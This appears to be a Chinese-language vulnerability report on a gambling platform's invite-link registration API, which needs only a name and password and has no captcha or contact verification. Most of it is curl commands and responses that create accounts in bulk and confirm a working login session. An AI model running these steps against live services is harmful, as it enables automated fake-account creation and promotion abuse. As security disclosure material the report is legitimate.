# 白标博彩邀请链接注册：仅 name+password，无验证码/联系方式校验

## 0. 结论

公开邀请链接注册接口 `POST /ajax/registration-link/<id>/register` 只要求 `{name,password}`。链接元信息接口自述 `recaptchaRequired:false`、`contact:null`，服务端不校验手机/邮箱/短信码。同一链接可重复建号，建号后立即可 `PUT /ajax/login` 登录拿 SessionId。

属注册接口防护缺失（批量建号 / 活动返水套利面），**不是账号接管**：首次登录仍有服务端强制联系方式绑定。

## 1. 前置条件

- 无需账号/Cookie（服务端会下发 `visitor_id`）。
- 邀请链接 id 从前端 SEO 跳转/推广链接即可获得（实测 `gk78xbql`）。
- 直连目标域；本机有代理时用 `curl --noproxy '*'`。

## 2. 复现步骤

### Step 1 读链接元信息
```bash
curl -s 'https://<TARGET>/ajax/registration-link/<id>' -H 'Accept: application/json'
# → 200 {"contact":null,"officialDomain":"...","recaptchaRequired":false}
```

### Step 2 探明必填字段
```bash
curl -s -X POST 'https://<TARGET>/ajax/registration-link/<id>/register' \
  -H 'Content-Type: application/json' -d '{}'
# → 400 {"errorCode":"VALIDATION_ERROR",
#        "message":"validation failed, error={name=field must not be null, password=field must not be null}"}
```

### Step 3 建号
```bash
curl -s -X POST 'https://<TARGET>/ajax/registration-link/<id>/register' \
  -H 'Content-Type: application/json' \
  -d '{"name":"tst17422a","password":"Test17422abc"}'
# → 200 {"name":"tst17422a","alias":"财神4234cet","redirectURL":"https://<sso-host>/sso/<uuid>"}
# 注意：注册响应本身不下发本站会话 Cookie
```

### Step 4 登录验证会话真实
```bash
curl -s -i -X PUT 'https://<TARGET>/ajax/login' \
  -H 'Content-Type: application/json' \
  -d '{"mode":"NAME","account":"tst17422a","password":"Test17422abc"}'
# → 200 + Set-Cookie: SessionId=<uuid>; HttpOnly; Secure
#   body 含 customerId / name / type=PLAYER / firstLoginContactRequired=true

curl -s 'https://<TARGET>/ajax/current-customer' -H 'Cookie: SessionId=<uuid>'
# → 200 {"currentCustomer":{"customerId":"...","name":"tst17422a",...}}
```

### Step 5 批量性
换新 visitor（清 Cookie 或新会话）重复 Step 3；第二个账号同样 200。

## 3. 判据

- 注册成功 = 200 且返回 `name/alias/redirectURL`；
- 批量性 = 同一链接 + 不同 visitor 连续两次 200；
- 会话真实 = `/ajax/current-customer` 返回本人非 null 数据。

## 4. 边界

- 客户端传 `type:"AGENT"` 被忽略，建号为 PLAYER（无注册期权限注入）。
- 首次登录后仍有服务端强制联系方式绑定（写接口回「请完成首次登录」），不能直接升级为账号接管或资金操作。
- 影响面 = 可脚本化批量注册、活动/返水套利、消耗运营资源；若平台有邀请奖励，可进一步评估刷量。

## 5. 失败常见原因

- 用户名已存在 → 校验错误，换名再试。
- 邀请链接失效/被关闭 → 元信息接口 404 或 `recaptchaRequired:true`。
- 代理改写/按 Host 分流 → `curl --noproxy '*'` 复测。
- **只注册不登录会误判「注册未生效」**：该接口注册响应不下发会话，必须再走 `/ajax/login`。
